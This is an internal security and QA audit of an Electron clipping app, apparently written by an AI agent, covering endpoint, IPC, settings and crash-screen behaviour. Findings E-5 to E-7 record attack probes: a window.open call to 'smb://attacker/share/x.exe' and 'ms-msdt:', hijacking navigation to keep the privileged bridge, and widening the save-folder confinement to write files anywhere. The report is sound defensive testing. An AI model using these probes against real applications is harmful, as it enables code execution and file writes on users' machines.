# Area E: Engine, jobs, data and security

Branch `rebuild/canvas` at `49c9a21`, worktree `/home/user/audit-wt/area-E`. No product code changed.

## Scope covered
Every engine endpoint (verbs, body shapes, hostile URLs, size limits, foreign Origin/Host, bind address), yt-dlp argument building, real ffmpeg cut/join/fallback trim, concurrency, cancel, retry, resume cache, cache usage/clear, tool status, silent yt-dlp update (unit level), IPC argument validation and path safety for file:*, clip:save, export:save, dialog:*, settings:set, diagnostics:*, youtube:*, signin:*, owner:check, both layers of the owner gate, secrets grep of `out/` and `dist/`, settings.json corruption and old shapes, diagnostics redaction, crash screen, Report a problem with the relay unreachable, updater policy (unit level), `npm audit --omit=dev`.

## How I ran it
Stub yt-dlp root `/tmp/claude-0/audit/stub-E` linked into this worktree's `electron/dist/resources/bin`; real ffmpeg, ffprobe, deno. I extended my private copy of the stub (not product code) so `--download-sections` really cuts the 30 s fixture with ffmpeg, can leave a `.part`, and can refuse section downloads. One app instance at a time under `xvfb-run`; endpoints hit from inside the page via `window.__API_BASE__`, raw Host/Origin requests from Node, IPC through `window.electronAPI`. All scripts are in `/mnt/project-files/audit/run-1/scripts/E/` (`lib.cjs` shared); captured output is in `/mnt/project-files/audit/run-1/proof/E/`. Re-run any one from the worktree with `PATH=/tmp/claude-0/realbin:$PATH xvfb-run -a --server-args="-screen 0 1440x900x24" node <script>` (`.ts` ones with `npx tsx`).

## User stories
1. **Clipper cuts a batch from one podcast.** Single 2-6 s, joined 1-3 + 10-15, range at the very end, 4 clips at once, the same clip twice at once. Real ffmpeg: 4.00 s, 7.02 s (copy join), 5.00 s; 4 parallel finished in 2.2 s; the twin request worked in a private folder. **Pass.** (`e02-jobs.cjs`)
2. **YouTube refuses the ranged request (403).** Falls back to whole-file download plus local trim: 4-9.5 s gave 5.52 s h264/yuv420p/aac; joined 3 sections 6.54 s; 40 ms and 1 ms ranges accepted; mp3 3.03 s; dub `es` selects `bestaudio[language=es]`; missing dub `fr` falls back to original. **Pass** for cutting; wrong label on the 403 itself, E-9. (`e14-fallback.cjs`)
3. **Changed mind mid-clip.** Two jobs running, cancel one: it answers 499 `cancelled`, the other finishes; cancel twice, cancel unknown id, cancel non-string, cancel after done all answer sanely (`found:false` or 400). **Pass.** (`e02-jobs.cjs`)
4. **Wi-Fi drops mid-download, then retry.** Failure leaves a 1 MB `.part`; retry says "Resuming, 1.0 MB already downloaded" and finishes; Clear cache removed 31 abandoned folders and skipped the finished clip waiting for hand-off. **Pass.** (`e16-resume.cjs`)
5. **Clear cache while four jobs run.** Removed only idle folders, skipped 12 in use. **Pass.** (`e02-jobs.cjs`)
6. **A web page in the clipper's browser pokes the engine.** Foreign Origin, `Origin: null`, rebinding Host, other port, POST text/plain: all 403. Bound to `127.0.0.1` only (`/proc/net/tcp`), LAN IP refused. **Pass.** (`e01-endpoints.cjs`, `e11-bind.cjs`)
7. **Hostile or buggy renderer calls IPC.** Traversal names, symlink out of the temp folder, files outside the Clips folder, non-strings, 20 MB values, 2M-byte payloads. Writes stay inside the chosen folders, nothing outside was touched. **Pass**, with E-7 and E-8. (`e03-ipc.cjs`)
8. **Laptop dies mid-session, settings under heavy use.** 300 concurrent `settings:set` against a 1.5 MB file, then SIGKILL: file valid, 300/300 keys, 5,000 bank rows intact, no `.tmp` left. **Pass.** (`e13-settings-race.cjs`)
9. **Returning user with a big history.** 5,000-row bank boots in 1.6 s and shows "5000 waiting"; 5,000 downloads boots in 1.4 s; each write 13 ms. **Pass.** (`e05-settings.cjs`)
10. **Upgrade from older settings.** `saveDir`/`saveDirs` only (4.x keys): boots, `clipsDir` derived, campaign, bank and downloads kept. BOM-prefixed file loads whole. Wrong types on 22 keys: no crash except one. **Pass**, with E-4. (`e05`, `e06`)
11. **settings.json gets truncated, null or garbage.** App boots to a blank first-run screen. **Fail**, E-3.
12. **First launch on a slow machine: yt-dlp's first probe fails once.** Start screen says "The download tools could not start. Try again." and stays that way. **Fail**, E-1. (`e12-toolstatus.cjs`, `e12b-toolstatus-tryagain.cjs`)
13. **The app crashes.** Crash screen has Try again and Reload only. **Fail**, E-2. (`e06`, `e18`)
14. **Report a problem with the relay down.** Send report shows "Saved. Clipr will send it when it can.", report kept in `clipper.pendingReports`, still there after a relaunch, note redacted (`jane@example.com` and `Cookie:` gone), no home path in the details. **Pass** up to the relay boundary. (`e07-report.cjs`)
15. **Signing in and out.** Cookie text import: wrong site, expired, CRLF good; jar file mode 600; no cookie value in main.log, settings.json or Copy/Read diagnostics; Disconnect deletes the jar. **Pass.** (`e19-cookies.cjs`)
16. **Owner gate from a public build.** `/api/channel/export`, `/cancel`, `/progress` all 404; `owner:check` false even called with `["*"]`; `export:save` answers "Could not save."; no channel UI in `dist/`. **Pass.**

## Findings

### E-1  Tool status is probed once and never again: one slow or failed first probe locks the start screen until relaunch
- **Severity**: major
- **Status**: confirmed
- **Steps**:
  1. Make yt-dlp fail its `--version` once at launch (stub `exitCode:1`; on a real Windows first run, an AV scan of the one-file `yt-dlp.exe` that outlasts the 10 s probe timeout does the same).
  2. Launch the app with a confirmed data folder. Start screen shows "The download tools could not start. Try again."
  3. Make yt-dlp healthy again. Click Try again, wait, reload the window, paste a valid video link and press Enter.
- **Expected**: The tool check recovers (Try again re-probes), and the clipper can open a video. decisions-current / icp: nothing the clipper does should need a restart to get one more clip out.
- **Actual**: `/api/tools` keeps answering `overall:"broken"`; Try again and reload change nothing; pasting a link stays on the start screen with the same message. `/api/info` meanwhile answers 200, so the tools are fine. Only a full relaunch clears it.
- **Proof**: `proof/E/e12-toolstatus.txt`, `proof/E/E-tools-stuck-broken-after-paste.png`, `scripts/E/e12-toolstatus.cjs`, `scripts/E/e12b-toolstatus-tryagain.cjs`
- **Suspected file**: `src/main/features/engine/services/toolStatus.ts:72-90` (`startToolProbe` is idempotent and `currentToolStatus` never re-probes; only `refreshToolProbe` after a yt-dlp update does)

### E-2  Crash screen has no Send report, no Copy details and no "reopened where you were" note
- **Severity**: major
- **Status**: confirmed
- **Steps**:
  1. Seed `settings.json` with `"clipper.clipsDir": 5` (any render throw works) and launch.
  2. Look at the screen.
- **Expected**: decisions-current "Help, tips and reports": "Crash: reopen where you were, a one-line note, Copy details, and Send report. Nothing is sent unless pressed" and "After a crash Clipr always offers Send report".
- **Actual**: "Something went wrong" with the raw JS message (`e.clipsDir.trim is not a function`) and two buttons, Try again and Reload window. No Send report, no Copy details, no note. Send report exists only in Help, which the crash screen cannot reach. The relay and pending-report retry therefore never see a crash.
- **Proof**: `proof/E/E-crash-screen-no-send-report.png`, `proof/E/e18-crashloop.txt`
- **Suspected file**: `src/renderer/src/shared/components/ErrorBoundary.tsx:19-47`

### E-3  A corrupt settings.json silently becomes an empty app; the kept copy is invisible and there is no restore
- **Severity**: major
- **Status**: confirmed
- **Steps**:
  1. Take a real `settings.json` (campaigns, workspaces, bank) and cut it at 60% (or write `null`, `[]`, garbage bytes).
  2. Launch.
- **Expected**: Nothing lost; at minimum tell the user their saved work could not be read and where the copy is, or offer to restore it. Brief: "does the app keep the user's data".
- **Actual**: App boots to the first-run screen with no campaigns, bank or videos and says nothing. The original is kept as `settings.json.corrupt-<hash>` in the user-data folder (data is recoverable by hand), but the next write replaces `settings.json` with defaults and nothing in the UI mentions it. Atomic writes make this rare (power loss and 300-write kill tests did not corrupt anything), but a disk-full or manual edit hits it.
- **Proof**: `proof/E/E-truncated-settings-silent-reset.png`, `proof/E/e05-settings.txt` (rows `truncated60`, `null`, `array`, `garbage`)
- **Suspected file**: `src/main/features/settings/services/settingsStore.ts:104-135`

### E-4  A wrong-typed `clipper.clipsDir` crashes the shell on every launch, with no way out in the app
- **Severity**: minor
- **Status**: confirmed
- **Steps**: 1. Set `"clipper.clipsDir": 5` in settings.json. 2. Launch. 3. Click Try again, then Reload window.
- **Expected**: Bad values fall back to defaults like the other 21 keys tested.
- **Actual**: Crash, and both buttons crash again; only editing the file by hand fixes it. 21 other wrong-typed keys (campaigns, tabs, bank, panel layout, flags, pendingReports, and so on) were all tolerated.
- **Proof**: `proof/E/e06-badshapes.txt` (row `clipsDirNum`), `proof/E/e18-crashloop.txt`
- **Suspected file**: `src/renderer/src/shared/utils/campaigns.ts:316`

### E-5  No navigation guard and no CSP: the main window can be sent to a foreign page that keeps the full `electronAPI`
- **Severity**: minor (hardening; needs a way to trigger navigation first)
- **Status**: confirmed
- **Steps**: 1. Launch. 2. From the page run `location.href = "http://localhost:<other port>/"`.
- **Expected**: Only the app's own origin may load in a window that carries the privileged preload bridge.
- **Actual**: The window navigates; the foreign page reports `typeof window.electronAPI === "object"` and `__API_BASE__` is a string, so it can call `setSetting`, `saveFile`, `readDiagnostics`, `importYouTubeCookiesText`, `probeYouTube`, and so on. There is no `will-navigate`/`will-redirect` handler and no Content-Security-Policy (no meta tag, no header).
- **Proof**: `proof/E/e04-nav.txt`, `scripts/E/e04-nav.cjs`
- **Suspected file**: `src/main/modules/windows/windows.ts:107` (add `will-navigate`), `src/renderer/index.html`

### E-6  `window.open` hands any URL scheme to `shell.openExternal`
- **Severity**: minor (hardening)
- **Status**: confirmed
- **Steps**: 1. Launch with `shell.openExternal` observed. 2. `window.open("smb://attacker/share/x.exe")`, `"ms-msdt:/id"`.
- **Expected**: Only `http:` and `https:` go to the OS.
- **Actual**: `smb://`, `ms-msdt:` and `about:blank` all reached `shell.openExternal` (`file://` and `javascript:` did not).
- **Proof**: `proof/E/e04-nav.txt` (`openedExternally`)
- **Suspected file**: `src/main/modules/windows/windows.ts:107-110`

### E-7  `settings:set` has no key list or size cap, and the "allowed save folders" are read from those same settings
- **Severity**: minor (hardening)
- **Status**: confirmed
- **Steps**: 1. From the page call `electronAPI.setSetting("clipper.clipsDir", "/")`. 2. Call `electronAPI.saveFile({dirPath:"/tmp/other", filename:"pwned.txt", data:[80]})`.
- **Expected**: Folder confinement that a page cannot widen for itself.
- **Actual**: Write succeeded outside the chosen folders. Same channel accepted a 20 MB value, `evil.key`, and `__proto__` (which sets the prototype of the in-memory cache).
- **Proof**: `proof/E/e03-ipc.txt` (`set clipsDir=/`, `fileSave after roots=/`)
- **Suspected file**: `src/main/ipc/settingsHandlers.ts:19-23`, `src/main/shared/utils/pathSafety.ts:50`

### E-8  Raw Node errors with stack lines and install paths come back from clip:save and file:save and become the clip's failure text
- **Severity**: minor
- **Status**: confirmed (IPC); the Export row showing it verbatim is likely from code (`useClipDownloadMutations.ts` throws `result.error`)
- **Steps**: 1. Set the Clips folder to a path that is actually a file (or a drive that is gone). 2. Call `saveClip` for a finished clip.
- **Expected**: Plain sentence and a next step (decisions: errors are a plain sentence). The engine's table has `save_folder_gone` and `disk_full`, but they only apply to yt-dlp output, not to this move.
- **Actual**: `Error: EEXIST: file already exists, mkdir '/tmp/e15-not-a-folder' |     at async Object.mkdir (node:internal/fs/promises:858:10) | at async saveClip (/home/user/audit-wt/area-E/out/main/index.cjs:1958:5) ...`. Also NUL bytes and over-long names raise raw errors. The clip is kept in temp (good), the user gets no next step.
- **Proof**: `proof/E/E-save-error-raw.txt`, `proof/E/e03-ipc.txt` (`clipSave nul`, `clipSave huge`, `clipSave fakeprefix`)
- **Suspected file**: `src/main/features/files/services/filesService.ts:61-63`, `src/main/modules/logger/logger.ts:112-117` (`describe` joins stack lines)

